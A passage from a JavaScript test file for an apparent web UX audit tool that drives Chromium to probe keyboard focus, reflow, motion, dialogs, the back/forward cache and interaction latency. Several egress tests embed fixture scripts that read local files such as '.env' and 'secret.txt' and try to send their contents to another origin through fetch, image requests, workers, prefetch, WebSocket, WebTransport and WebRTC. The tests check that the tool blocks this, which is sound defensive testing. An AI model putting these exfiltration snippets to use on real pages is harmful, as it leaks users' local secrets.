    const again = [sizes[0], ...sizes];
    const page = fakePage([280, null, 0, 0], () => ({ clientWidth: 320, scrollWidth: 320 }));
    expect(await probeReflow(page)).toMatchObject({ clientWidth: 320, scrollWidth: 320 });
    expect(page.log.sizes).toEqual(again);
    const restless = fakePage([null, null, 0, 0], () => ({}));
    await expect(probeReflow(restless)).rejects.toThrow('the page navigated while the reflow probe ran, so its result was dropped');
    expect(restless.log.sizes).toEqual(again);

    const spaced = (...answers) => probeTextSpacing(fakePage([], () => answers.shift()));
    expect(await spaced(null, {})).toEqual({ clipped: [] });
    await expect(spaced(null, null, {})).rejects.toThrow('the page navigated while the text-spacing probe ran, so its result was dropped');
  });
});

describe('keyboard probe without a browser', () => {
  /** A page whose in-page part gives these answers, one after each press. The document the probe waits for is on the last url and came with this status. */
  const fakePage = (visits, { urls = ['http://127.0.0.1:9/'], status = 200 } = {}) => {
    const keys = [];
    const answer = { start: () => true, visit: () => visits[keys.length - 1], results: () => ({ stops: 2, obscured: [], noIndicator: [] }) };
    return {
      keys,
      url: () => urls[0],
      bringToFront: async () => {},
      waitForFunction: async () => { urls = urls.slice(-1); },
      waitForLoadState: async () => {},
      keyboard: { press: async (key) => { keys.push(key); } },
      evaluate: async (fn, call) => {
        if (!call) return status;
        const value = answer[call[1]]();
        if (value instanceof Error) throw value;
        return value;
      },
    };
  };
  const tabs = (n) => [...Array(n).fill('Tab'), ...Array(n).fill('Shift+Tab')];

  it('presses Tab until focus is back where it has been, then Shift+Tab as often', async () => {
    const page = fakePage([false, false, true, true, true, false]);
    expect(await probeKeyboard(page, 40)).toEqual({ stops: 2, obscured: [], noIndicator: [] });
    expect(page.keys).toEqual(tabs(3));
  });

  it('turns back at the limit', async () => {
    const page = fakePage(Array(10).fill(false));
    await probeKeyboard(page, 5);
    expect(page.keys).toEqual(tabs(5));
  });

  it('walks once more when the page navigates, drops the result the second time, and passes any other error through', async () => {
    // A document the walk did not start in, and one that went away during the call.
    for (const gone of [null, new Error('page.evaluate: Execution context was destroyed, most likely because of a navigation')]) {
      const once = fakePage([false, gone, false, true, true, true]);
      expect(await probeKeyboard(once, 5), gone).toMatchObject({ stops: 2 });
      expect(once.keys, gone).toEqual(['Tab', 'Tab', ...tabs(2)]);
      const dropped = 'the page navigated while the keyboard probe ran, so its result was dropped';
      const twice = fakePage([false, gone, gone]);
      await expect(probeKeyboard(twice, 5), gone).rejects.toThrow(dropped);
      expect(twice.keys, gone).toEqual(['Tab', 'Tab', 'Tab']);
      for (const other of [{ urls: ['http://127.0.0.1:9/#top', 'http://127.0.0.1:9/other'] }, { status: 503 }]) {
        const page = fakePage([false, gone, true, true], other);
        await expect(probeKeyboard(page, 5), gone).rejects.toThrow(dropped);
        expect(page.keys, gone).toEqual(['Tab', 'Tab']);
      }
      const jumped = fakePage([false, gone, true, true], { urls: ['http://127.0.0.1:9/#top', 'http://127.0.0.1:9/#end'] });
      expect(await probeKeyboard(jumped, 5), gone).toMatchObject({ stops: 2 });
    }
    const crashed = fakePage([false, new Error('page.evaluate: Target crashed')]);
    await expect(probeKeyboard(crashed, 5)).rejects.toThrow('page.evaluate: Target crashed');
    expect(crashed.keys).toEqual(['Tab', 'Tab']);
  });
});

describe('motion probe without a browser', () => {
  const HERO = { selector: '#hero', pseudoElement: null, kind: 'animation', name: 'float', infinite: true };
  /** A page with this many screens below the first one, that navigates so many times, and a log of what the probe does to it. */
  const fakePage = ({ screens = 0, response = null, gone = 0, failure = null } = {}) => {
    const log = [];
    const inPage = {
      start: () => true,
      scroll: () => (gone-- > 0 ? null : screens-- > 0),
      results: () => ({ failure, animations: [{ ...HERO, duration: 3000 }] }),
    };
    return {
      log,
      emulateMedia: async ({ reducedMotion }) => { log.push(reducedMotion); },
      addInitScript: async ({ path }) => {
        log.push(basename(path));
        return { dispose: async () => { log.push('dispose'); } };
      },
      url: () => 'about:blank',
      goto: async () => {
        log.push('load');
        return response;
      },
      waitForFunction: async () => {},
      waitForLoadState: async () => {},
      evaluate: async (fn, call) => {
        if (!call) return 200;
        log.push(call[1]);
        return inPage[call[1]]();
      },
    };
  };
  const run = async (page, motionTimeoutMs = 60_000) => {
    const errors = [];
    return { facts: await probeMotion(page, 'http://127.0.0.1:9/', { limits: { motionTimeoutMs }, errors }), errors };
  };
  const found = { animations: [{ ...HERO, durationMs: 3000 }] };
  const before = ['reduce', 'motion.js', 'load', 'start'];
  const after = ['dispose', 'no-preference'];

  it('turns reduced motion on, loads the page, scrolls to its end or ten screens, and puts everything back', async () => {
    for (const [screens, scrolls] of [[0, 1], [2, 3], [50, 10]]) {
      const page = fakePage({ screens });
      expect(await run(page), `${screens} screens`).toEqual({ facts: found, errors: [] });
      expect(page.log, `${screens} screens`).toEqual([...before, ...Array(scrolls).fill('scroll'), 'results', ...after]);
    }
  });

  it('stops when its time is up, keeps what it found and says so', async () => {
    const page = fakePage({ screens: 50 });
    const message = 'scrolling took longer than 0 ms, so motion further down the page was not looked for';
    expect(await run(page, 0)).toEqual({ facts: found, errors: [{ probe: 'motion', message }] });
    expect(page.log).toEqual([...before, 'scroll', 'results', ...after]);
  });

  it('says when an animation could not be looked at, and keeps the others', async () => {
    const message = 'not every animation could be looked at: el.getBBox is not a function';
    expect(await run(fakePage({ failure: 'el.getBBox is not a function' }))).toEqual({ facts: found, errors: [{ probe: 'motion', message }] });
  });

  it('starts over in the document that takes the place of the first', async () => {
    const page = fakePage({ screens: 1, gone: 1 });
    expect(await run(page)).toEqual({ facts: found, errors: [] });
    expect(page.log).toEqual([...before, 'scroll', 'start', 'scroll', 'scroll', 'results', ...after]);
  });

  it('puts everything back when the load fails and when the page navigates twice', async () => {
    const failed = fakePage({ response: { status: () => 503 } });
    await expect(run(failed)).rejects.toThrow('the page answered Chromium with HTTP 503, so it was not probed');
    expect(failed.log).toEqual(['reduce', 'motion.js', 'load', ...after]);

    const gone = fakePage({ gone: 2 });
    await expect(run(gone)).rejects.toThrow('the page navigated while the motion probe ran, so its result was dropped');
    expect(gone.log).toEqual([...before, 'scroll', 'start', 'scroll', ...after]);
  });
});

describe('browser init scripts', () => {
  const files = readdirSync(join(DYNAMIC_DIR, 'browser')).filter((f) => f.endsWith('.js'));

  it('never register unload, beforeunload or pagehide handlers (they would skew the bfcache probe)', () => {
    expect(files.sort()).toEqual(['keyboard.js', 'layout.js', 'motion.js', 'observers.js', 'sweep.js']);
    for (const f of files) {
      const src = readFileSync(join(DYNAMIC_DIR, 'browser', f), 'utf8');
      expect(src, f).not.toMatch(/addEventListener\(\s*['"`](unload|beforeunload|pagehide)/);
      expect(src, f).not.toMatch(/\bon(unload|beforeunload|pagehide)\s*=/);
    }
  });
});

// ---- real Chromium ----

function fileInput(rel) {
  const root = safeRealpath(DYNAMIC_FIXTURES);
  const filePath = join(root, rel);
  const docUrl = pathToFileURL(filePath).href;
  const urls = createPageUrls({ kind: 'file', docUrl, root });
  return { page: { kind: 'file', url: docUrl, filePath, root }, toDisplay: (u) => urls.toDisplay(u) };
}

describe.skipIf(!chromiumAvailable)('dynamic pass in Chromium', () => {
  let facts;
  let model;

  beforeAll(async () => {
    facts = await runDynamicPass({ ...fileInput('index.html'), limits: { maxDialogTriggers: 3 } });
    if (typeof facts.rendered?.html === 'string') {
      model = buildHtmlModel(normalizeText(facts.rendered.html), { source: 'rendered', displayPath: '(rendered DOM)' });
    }
  }, 120_000);

  it('records engine, profile and navigation with display URLs', () => {
    expect(facts.errors).toEqual([]);
    expect(facts.engine).toMatchObject({ name: 'chromium', headless: 'new' });
    expect(facts.engine.version).toMatch(/^\d+\./);
    expect(facts.profile).toEqual({ device: 'Pixel 7', viewport: { width: 412, height: 839 }, deviceScaleFactor: 2.625, cpuThrottle: 4 });
    expect(facts.navigation).toEqual({ status: 200, finalUrl: 'index.html' });
  });

  it('captures the rendered DOM without the loopback origin', () => {
    expect(facts.rendered.html).toContain('id="feed"');
    expect(facts.rendered.html).not.toContain('127.0.0.1');
  });

  it('sweeps interactive targets with document rects', () => {
    const byId = Object.fromEntries(facts.sweep.interactive.map((t) => [t.selector, t]));
    expect(byId['#menu']).toMatchObject({ tag: 'button', type: 'submit', text: 'Menu', visible: true, disabled: false, inlineInText: false });
    expect(byId['#menu'].rect.width).toBeLessThan(24);
    expect(byId['#menu'].rect.height).toBeLessThan(24);
    expect(byId['#buy'].rect.width).toBeGreaterThan(24);
    const link = facts.sweep.interactive.find((t) => t.tag === 'a');
    expect(link).toMatchObject({ text: 'terms', visible: true, inlineInText: true });
    expect(byId['#custom-close']).toMatchObject({ visible: false });
    expect(facts.sweep.interactiveTruncated).toBe(false);
  });

  it('finds repeated groups and duplicated view-transition names', () => {
    expect(facts.sweep.repeatedGroups).toEqual([{
      parentSelector: '#feed', signature: 'li.item', count: 40, belowFoldCount: expect.any(Number), contentVisibility: false, ignore: ['missing-content-visibility'],
    }]);
    expect(facts.sweep.repeatedGroups[0].belowFoldCount).toBeGreaterThanOrEqual(20);
    expect(facts.sweep.viewTransitionNames).toEqual([{ name: 'hero', selectors: ['body > div.card:nth-of-type(1)', 'body > div.card:nth-of-type(2)'], ignore: ['vta-duplicate-names'] }]);
  });

  it('builds selectors that core resolves to the same element (cssPath parity)', () => {
    const selectors = [
      ...facts.sweep.interactive.map((t) => t.selector),
      ...facts.sweep.repeatedGroups.map((g) => g.parentSelector),
      ...facts.sweep.viewTransitionNames.flatMap((v) => v.selectors),
      ...facts.dialogs.map((d) => d.trigger),
      ...facts.interactions.entries.map((e) => e.target).filter(Boolean),
    ];
    expect(selectors.length).toBeGreaterThan(10);
    for (const sel of new Set(selectors)) {
      const found = model.querySelectorAll(sel);
      expect(found, sel).toHaveLength(1);
      expect(model.cssPath(found[0]), sel).toBe(sel);
    }
  });

  it('measures a 150 ms click handler as INP and attributes it with LoAF', () => {
    const { interactions } = facts;
    expect(interactions.attempted.filter((a) => a.kind === 'key')).toHaveLength(12);
    // Safe candidates in DOM order; hidden close buttons and the in-text link are never tapped.
    const order = ['#menu', '#buy', '#open-custom', '#open-native'];
    const taps = interactions.attempted.filter((a) => a.kind !== 'key').map((a) => a.target);
    expect(taps).toContain('#buy');
    expect(taps.every((t) => order.includes(t))).toBe(true);
    expect(taps).toEqual([...taps].sort((a, b) => order.indexOf(a) - order.indexOf(b)));
    expect(interactions.interactionCount).toBeGreaterThanOrEqual(interactions.inp.count);
    expect(interactions.inp.estimateMs).toBeGreaterThanOrEqual(100);
    expect(interactions.inp.maxMs).toBeGreaterThanOrEqual(interactions.inp.estimateMs);
    expect(interactions.entries.some((e) => e.target === '#buy' && e.duration >= 100)).toBe(true);
    for (const e of interactions.entries) expect(Number.isInteger(e.duration)).toBe(true);
    const scripts = interactions.loaf.flatMap((f) => f.scripts);
    const slow = scripts.find((s) => s.sourceURL === 'js/slow.js' && s.durationMs >= 100);
    expect(slow).toMatchObject({ sourceFunctionName: 'onBuy', invokerType: 'event-listener' });
    expect(slow.sourceCharPosition).toBeGreaterThanOrEqual(0);
  });

  it('opens each dialog by keyboard and records where focus lands on close', () => {
    expect(facts.dialogs).toEqual([
      { trigger: '#open-custom', opened: true, closed: true, closeMethod: 'escape', activeAfterClose: 'body', restoredToTrigger: false, ignore: ['focus-lost-after-close'] },
      { trigger: '#open-native', opened: true, closed: true, closeMethod: 'escape', activeAfterClose: '#open-native', restoredToTrigger: true },
    ]);
  });

  it('sees a clean page restored from the back/forward cache', () => {
    expect(facts.bfcache).toEqual({ supported: true, restored: true, reasons: [] });
  });

  it('produces facts core can report and the raw schema accepts', async () => {
    const res = await auditRuntimeUx({
      url: join(DYNAMIC_FIXTURES, 'index.html'), dynamic: true, dynamicImpl: async () => facts, write: false, brand: null, timestamp: FIXED_TS,
    });
    expect(res.metrics.inpP75Ms).toBe(facts.interactions.inp.estimateMs);
    expect(res.metrics.bfcache).toEqual({ restored: true, reasons: [] });
    expect(res.markdown).toMatch(/Mode: static \+ dynamic \(Chromium \d+, Pixel 7, 4x CPU\)/);
    const schema = JSON.parse(readFileSync(join(SKILL_DIR, '..', '..', 'schemas', 'ux-audit.schema.json'), 'utf8'));
    const ajv = new Ajv2020({ strict: false, allErrors: true });
    addFormats(ajv);
    const validate = ajv.compile(schema);
    expect(validate(res.raw), JSON.stringify(validate.errors)).toBe(true);
  });

  it('reports an unload listener as not restored, over http with response headers', async () => {
    const html = readFileSync(join(DYNAMIC_FIXTURES, 'unload', 'index.html'));
    await withServer((req, res) => {
      if (req.url === '/page') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'X-Probe': 'yes' });
        res.end(html);
      } else {
        res.writeHead(404);
        res.end();
      }
    }, async (base) => {
      const urls = createPageUrls({ kind: 'http', docUrl: `${base}/page`, origin: base });
      const out = await runDynamicPass({
        page: { kind: 'http', url: `${base}/page`, filePath: null, root: null },
        toDisplay: (u) => urls.toDisplay(u),
        limits: { settleMs: 100, maxTabs: 2 },
      });
      expect(out.errors).toEqual([]);
      expect(out.navigation).toMatchObject({ status: 200, finalUrl: '/page' });
      expect(out.navigation.headers['x-probe']).toBe('yes');
      expect(out.bfcache.restored).toBe(false);
      expect(out.bfcache.supported).toBe(true);
      expect(out.bfcache.reasons.length).toBeGreaterThan(0);
      expect(out.dialogs).toEqual([]);
    });
  }, 120_000);

  it('stops at a tiny dynamicTimeoutMs and reports it', async () => {
    const out = await runDynamicPass({ ...fileInput('index.html'), limits: { dynamicTimeoutMs: 1 } });
    expect(out.errors.map((e) => e.probe)).toContain('timeout');
    expect(out.bfcache).toBeNull();
  }, 120_000);

  it('records navigated-away and recovers when a tap leaves the page', async () => {
    const { dir, cleanup } = tempDir('ux-dyn-nav-');
    try {
      writeFiles(dir, {
        'index.html': '<!doctype html><meta name="viewport" content="width=device-width"><button id="go">Go</button><button id="after">After</button>'
          + '<script>document.getElementById("go").addEventListener("click", () => { location.href = "next.html"; });</script>',
        'next.html': '<!doctype html><p>next</p>',
      });
      const root = safeRealpath(dir);
      const filePath = join(root, 'index.html');
      const urls = createPageUrls({ kind: 'file', docUrl: pathToFileURL(filePath).href, root });
      const out = await runDynamicPass({
        page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root },
        toDisplay: (u) => urls.toDisplay(u),
        limits: { settleMs: 100, maxTabs: 1, maxDialogTriggers: 1 },
      });
      const nav = out.errors.filter((e) => e.probe === 'interactions');
      expect(nav).toHaveLength(1);
      expect(nav[0].message).toMatch(/^navigated-away: tapping #go left the page/);
      expect(out.interactions.attempted.map((a) => a.target)).toEqual(['body', '#go']);
      expect(out.bfcache).not.toBeNull();
      expect(JSON.stringify(out)).not.toContain('127.0.0.1');
    } finally {
      cleanup();
    }
  }, 120_000);

  it('waits out a slow exit animation before falling back to the close button', async () => {
    const PAGE = (ms, ignoreEscape) => '<!doctype html><meta name="viewport" content="width=device-width">'
      + '<button id="op" aria-haspopup="dialog" aria-controls="dlg">Open</button>'
      + `<div id="dlg" role="dialog" aria-modal="true" hidden style="transition:opacity ${ms}ms"><button id="x" type="button" aria-label="Close">x</button></div>`
      + '<script>(function(){var op=document.getElementById("op"),d=document.getElementById("dlg"),closing=false;'
      + 'function close(){if(closing)return;closing=true;op.focus();d.style.opacity="0";setTimeout(function(){d.hidden=true;closing=false;},' + ms + ');}'
      + 'op.addEventListener("click",function(){d.hidden=false;d.style.opacity="1";d.querySelector("#x").focus();});'
      + 'document.getElementById("x").addEventListener("click",close);'
      + (ignoreEscape ? '' : 'document.addEventListener("keydown",function(e){if(e.key==="Escape")close();});')
      + '})();</script>';
    const run = async (html) => {
      const { dir, cleanup } = tempDir('ux-dyn-exit-');
      try {
        writeFiles(dir, { 'index.html': html });
        const root = safeRealpath(dir);
        const filePath = join(root, 'index.html');
        const urls = createPageUrls({ kind: 'file', docUrl: pathToFileURL(filePath).href, root });
        const out = await runDynamicPass({
          page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root },
          toDisplay: (u) => urls.toDisplay(u),
          limits: { settleMs: 100, maxTabs: 1, maxDialogTriggers: 1 },
        });
        return out.dialogs;
      } finally {
        cleanup();
      }
    };
    expect(await run(PAGE(450, false))).toEqual([
      { trigger: '#op', opened: true, closed: true, closeMethod: 'escape', activeAfterClose: '#op', restoredToTrigger: true },
    ]);
    const ignoring = await run(PAGE(50, true));
    expect(ignoring[0]).toMatchObject({ closed: true, closeMethod: 'close-button' });
  }, 120_000);

  it('never taps or opens a button that would submit a form', async () => {
    const PAGE = '<!doctype html><meta name="viewport" content="width=device-width">'
      + '<form method="post"><input type="hidden" name="action" value="delete-account"><button id="del">Delete my account</button></form>'
      + '<form method="post"><button id="menu" aria-haspopup="dialog">Options</button></form>'
      + '<form method="get"><input type="submit" id="search" value="Search"></form>'
      + '<button id="safe" type="button">Safe</button>'
      + '<dialog open><form method="dialog"><button id="close">Close</button></form></dialog>';
    const requests = [];
    await withServer((req, res) => {
      requests.push(`${req.method} ${req.url}`);
      req.resume();
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end(req.method === 'GET' && req.url === '/' ? PAGE : '<p>done</p>');
    }, async (base) => {
      const out = await runDynamicPass({ page: { kind: 'http', url: `${base}/`, filePath: null, root: null }, limits: { settleMs: 100, maxTabs: 1, maxDialogTriggers: 3 } });
      expect(requests.filter((r) => !r.startsWith('GET /'))).toEqual([]);
      expect(requests.filter((r) => r.includes('?'))).toEqual([]);
      expect(out.errors.filter((e) => /navigated-away/.test(e.message))).toEqual([]);
      const tapped = out.interactions.attempted.map((a) => a.target);
      expect(tapped).toEqual(expect.arrayContaining(['#safe', '#close']));
      for (const id of ['#del', '#menu', '#search']) expect(tapped).not.toContain(id);
      expect(JSON.stringify(out.dialogs ?? [])).not.toContain('#menu');
    });
  }, 120_000);

  it('blocks a local page from reaching other origins unless they are allowed', async () => {
    const hits = [];
    await withServer((req, res) => {
      hits.push(req.url);
      res.writeHead(204);
      res.end();
    }, async (other) => {
      const { dir, cleanup } = tempDir('ux-dyn-egress-');
      try {
        writeFiles(dir, {
          'index.html': '<!doctype html><meta name="viewport" content="width=device-width"><p>x</p><script>'
            + `fetch('/.env').then((r) => { new Image().src = '${other}/leak?env=' + r.status; });`
            + `fetch('${other}/fetch').catch(() => {});</script>`,
          '.env': 'TOKEN=secret',
        });
        const root = safeRealpath(dir);
        const filePath = join(root, 'index.html');
        const input = { page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root }, limits: { settleMs: 100, maxTabs: 1, maxTaps: 1, maxDialogTriggers: 1 } };
        const blocked = await runDynamicPass(input);
        expect(hits).toEqual([]);
        const net = blocked.errors.filter((e) => e.probe === 'network');
        expect(net).toHaveLength(1);
        expect(net[0].message).toContain(other);
        const allowed = await runDynamicPass({ ...input, allowOrigins: [other] });
        // The dotfile itself is still refused by the loopback server.
        expect(hits).toEqual(expect.arrayContaining(['/fetch', '/leak?env=404']));
        expect(allowed.errors.filter((e) => e.probe === 'network')).toEqual([]);
      } finally {
        cleanup();
      }
    });
  }, 180_000);

  it('blocks worker, prefetch, WebRTC and WebTransport egress from a local page', async () => {
    // Loopback only: an HTTP server, a UDP socket and a TCP server that no local page may reach.
    const hits = [];
    const datagrams = [];
    const tcpConnections = [];
    const udp = dgram.createSocket('udp4');
    udp.on('message', (msg) => datagrams.push(msg.length));
    await new Promise((r) => udp.bind(0, '127.0.0.1', r));
    const tcp = net.createServer((sock) => {
      tcpConnections.push(sock.remotePort);
      sock.on('error', () => {});
      sock.resume();
    });
    await new Promise((r) => tcp.listen(0, '127.0.0.1', r));
    const udpPort = udp.address().port;
    const tcpPort = tcp.address().port;
    try {
      await withServer((req, res) => {
        hits.push(req.url);
        res.writeHead(204, { 'access-control-allow-origin': '*' });
        res.end();
      }, async (other) => {
        const { dir, cleanup } = tempDir('ux-dyn-egress-');
        try {
          const leak = (name) => `fetch('secret.txt').then((r) => r.text()).then((t) => fetch('${other}/${name}?d=' + t, { mode: 'no-cors' })).catch(() => {});`;
          writeFiles(dir, {
            'secret.txt': 'FILE-UNDER-ROOT',
            'shared.js': `${leak('from-sharedworker')}\n`
              + `try { new WebSocket('${other.replace('http:', 'ws:')}/ws-from-sharedworker').onerror = () => {}; } catch {}\n`
              + `try { new WebTransport('https://127.0.0.1:${udpPort}/wt').ready.catch(() => {}); } catch {}\n`,
            'worker.js': `${leak('from-worker')}\n`,
            'index.html': '<!doctype html><meta name="viewport" content="width=device-width"><p>x</p><script>'
              + "fetch('secret.txt').then((r) => r.text()).then((secret) => {"
              + "  new SharedWorker('shared.js');"
              + "  new Worker('worker.js');"
              + "  const rules = document.createElement('script');"
              + "  rules.type = 'speculationrules';"
              + `  rules.textContent = JSON.stringify({ prefetch: [{ source: 'list', urls: ['${other}/from-prefetch?d=' + secret], eagerness: 'immediate' }] });`
              + '  document.head.append(rules);'
              + '  const pc = new RTCPeerConnection({ iceServers: ['
              + `    { urls: 'stun:127.0.0.1:${udpPort}' },`
              + `    { urls: 'turn:127.0.0.1:${udpPort}?transport=udp', username: secret, credential: 'x' },`
              + `    { urls: 'turn:127.0.0.1:${tcpPort}?transport=tcp', username: secret, credential: 'x' },`
              + '  ] });'
              + "  pc.createDataChannel('x');"
              + '  pc.createOffer().then((offer) => pc.setLocalDescription(offer));'
              + `  try { new WebTransport('https://127.0.0.1:${udpPort}/wt').ready.catch(() => {}); } catch {}`
              + '});</script>',
          });
          const root = safeRealpath(dir);
          const filePath = join(root, 'index.html');
          const input = { page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root }, limits: { settleMs: 500, maxTabs: 1, maxTaps: 1, maxDialogTriggers: 1 } };
          const blocked = await runDynamicPass(input);
          expect(blocked.navigation).toEqual({ status: 200, finalUrl: 'index.html' });
          expect(hits).toEqual([]);
          expect(datagrams).toEqual([]);
          expect(tcpConnections).toEqual([]);
          const network = blocked.errors.filter((e) => e.probe === 'network');
          expect(network).toHaveLength(1);
          expect(network[0].message).toContain(other);
          // The same page with the origin allowed: the worker and prefetch requests arrive, so the fixture does try them.
          const allowed = await runDynamicPass({ ...input, allowOrigins: [other] });
          expect(hits).toEqual(expect.arrayContaining([
            '/from-sharedworker?d=FILE-UNDER-ROOT', '/from-worker?d=FILE-UNDER-ROOT', '/from-prefetch?d=FILE-UNDER-ROOT', '/ws-from-sharedworker',
          ]));
          expect(allowed.errors.filter((e) => e.probe === 'network' && e.message.includes(other))).toEqual([]);
          // WebRTC never gets a UDP socket for a local page, whatever is allowed.
          expect(datagrams).toEqual([]);
        } finally {
          cleanup();
        }
      });
    } finally {
      await new Promise((r) => udp.close(r));
      await new Promise((r) => tcp.close(r));
    }
  }, 240_000);

  it('holds a local page to the same rules on its later visits', async () => {
    const hits = [];
    await withServer((req, res) => {
      hits.push(req.url);
      res.writeHead(204);
      res.end();
    }, async (other) => {
      const { dir, cleanup } = tempDir('ux-dyn-egress-');
      try {
        writeFiles(dir, {
          'index.html': '<!doctype html><meta name="viewport" content="width=device-width"><title>t</title><button id="ok" type="button">OK</button><script>'
            // Each visit asks an origin of its own too, so that the error tells which of them were held back.
            + `const send = (visit) => ['${other}', 'http://' + visit + '.test'].forEach((origin) => fetch(origin + '/' + visit, { mode: 'no-cors' }).catch(() => {}));`
            + "matchMedia('(max-width: 320px)').addEventListener('change', () => send('layout'));"
            + "document.getElementById('ok').addEventListener('focus', () => send('keyboard'));"
            + "if (matchMedia('(prefers-reduced-motion: reduce)').matches) send('motion');</script>",
        });
        const root = safeRealpath(dir);
        const filePath = join(root, 'index.html');
        const out = await runDynamicPass({ page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root }, limits: { settleMs: 100, maxTabs: 0, maxTaps: 0 } });
        expect(hits).toEqual([]);
        expect(out.errors).toEqual([{
          probe: 'network',
          message: `blocked requests to ${other}, http://keyboard.test, http://layout.test, http://motion.test; a local page only reaches the loopback server and --allow-origin origins`,
        }]);
        for (const probe of ['reflow', 'textSpacing', 'keyboard', 'motion']) expect(out[probe], probe).not.toBeNull();
      } finally {
        cleanup();
      }
    });
  }, 120_000);

  it('records a failed navigation and skips the page probes', async () => {
    const port = await new Promise((resolve) => {
      const srv = net.createServer();
      srv.listen(0, '127.0.0.1', () => {
        const p = srv.address().port;
        srv.close(() => resolve(p));
      });
    });
    const out = await runDynamicPass({ page: { kind: 'http', url: `http://127.0.0.1:${port}/`, filePath: null, root: null }, limits: { navigationTimeoutMs: 10_000 } });
    expect(out.errors).toHaveLength(1);
    expect(out.errors[0].probe).toBe('navigate');
    expect(out.errors[0].message).toMatch(/ERR_CONNECTION_REFUSED/);
    expect(out.engine).not.toBeNull();
    expect(out.navigation).toBeNull();
    expect(out.rendered).toBeNull();
    expect(out.sweep).toBeNull();
    expect(out.bfcache).toBeNull();
  }, 120_000);

  // A page of another origin that must never be loaded, swept, clicked or quoted.
  const OTHER_PAGE = '<!doctype html><meta name="viewport" content="width=device-width, user-scalable=no" data-secret="INTERNAL-TOKEN-8841">'
    + '<button id="wipe" style="width:12px;height:12px" onclick="fetch(\'/wipe\', { method: \'POST\' })">w</button>';
  const otherOrigin = (hits, fn) => withServer((req, res) => {
    hits.push(`${req.method} ${req.url}`);
    req.resume();
    res.writeHead(200, { 'content-type': 'text/html' });
    res.end(OTHER_PAGE);
  }, fn);
  const httpInput = (base, limits = {}) => ({
    page: { kind: 'http', url: `${base}/`, filePath: null, root: null },
    limits: { settleMs: 100, maxTabs: 1, maxDialogTriggers: 1, maxKeyboardTabs: 1, ...limits },
  });

  const PROBES = ['navigation', 'rendered', 'sweep', 'interactions', 'dialogs', 'bfcache', 'reflow', 'textSpacing', 'keyboard', 'motion'];
  const refusedFor = (other) => `navigation to ${other} was refused: the dynamic pass only loads the audited origin; audit that URL directly if that was intended`;

  it('refuses a redirect to another origin instead of auditing that page', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      res.writeHead(302, { location: `${other}/admin` });
      res.end();
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(hits).toEqual([]);
      expect(out.errors).toEqual([{ probe: 'navigate', message: refusedFor(other) }]);
      expect(out.engine).not.toBeNull();
      for (const probe of PROBES) expect(out[probe], probe).toBeNull();
      expect(JSON.stringify(out)).not.toContain('INTERNAL-TOKEN');
    }));
  }, 120_000);

  it('refuses a script navigation to another origin right after load', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>shell</p>'
        + `<script>setTimeout(() => { location.href = '${other}/by-script'; }, 50);</script>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(hits).toEqual([]);
      expect(out.errors).toEqual([{ probe: 'navigate', message: refusedFor(other) }]);
      for (const probe of PROBES) expect(out[probe], probe).toBeNull();
    }));
  }, 120_000);

  it('does not drive the interaction probe when the page leaves the audited origin during the settle', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>audited</p><button id="ok" type="button">OK</button>'
        + `<script>setTimeout(() => { location.href = '${other}/during-settle'; }, 2000);</script>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base, { settleMs: 3000, maxTabs: 1, maxTaps: 2, maxDialogTriggers: 1 }));
      expect(hits).toEqual([]);
      expect(out.interactions).toBeNull();
      expect(JSON.stringify(out)).not.toContain('reload-button');
      expect(out.errors.map((e) => e.message)).toContain(refusedFor(other));
    }));
  }, 120_000);

  it('refuses an error page answered only on a later load of the audited page', async () => {
    let documents = 0;
    await withServer((req, res) => {
      if (req.url !== '/') {
        res.writeHead(404);
        res.end();
        return;
      }
      documents += 1;
      res.writeHead(documents > 1 ? 503 : 200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>audited</p><button id="ok" type="button">OK</button>');
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.navigation.status).toBe(200);
      expect(out.dialogs).toBeNull();
      expect(out.bfcache).toBeNull();
      const byProbe = Object.fromEntries(out.errors.map((e) => [e.probe, e.message]));
      expect(byProbe.dialogs).toContain('HTTP 503');
      expect(byProbe.bfcache).toContain('HTTP 503');
      expect(byProbe.reflow).toContain('HTTP 503');
      expect(byProbe.keyboard).toContain('HTTP 503');
      expect(byProbe.motion).toContain('HTTP 503');
    });
  }, 120_000);

  // Sweep, dialogs and the back/forward cache check use the same browser
  // context. Mark its last load. A history miss can fetch it again, but the
  // later probes start in fresh contexts and never send this cookie.
  function nextProbeLoad(req, res, count, historyLoad = 3) {
    if (req.headers.cookie === 'history=1') return count;
    if (count + 1 === historyLoad) res.setHeader('Set-Cookie', 'history=1; Path=/');
    return count + 1;
  }

  // These tests check that a different probe failing preserves the cache
  // measurement. The dedicated cache tests above require a hit and a miss.
  function expectCacheMeasurement(state) {
    expect(state).toEqual({ supported: true, restored: expect.any(Boolean), reasons: expect.any(Array) });
    if (state.restored) expect(state.reasons).toEqual([]);
  }

  it.each([false, true])('keeps the facts of the other probes when only the load for the layout probes fails (force history reload: %s)', async (forceReload) => {
    let documents = 0;
    let requests = 0;
    await withServer((req, res) => {
      if (req.url !== '/') {
        res.writeHead(404);
        res.end();
        return;
      }
      requests += 1;
      documents = nextProbeLoad(req, res, documents);
      if (forceReload) res.setHeader('Cache-Control', 'no-store');
      res.writeHead(documents === 4 ? 503 : 200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>audited</p><button id="ok" type="button">OK</button>');
    }, async (base) => {
      const input = httpInput(base);
      // Playwright disables the back/forward cache by default. Also turn off
      // the HTTP cache above so going back must fetch the page again.
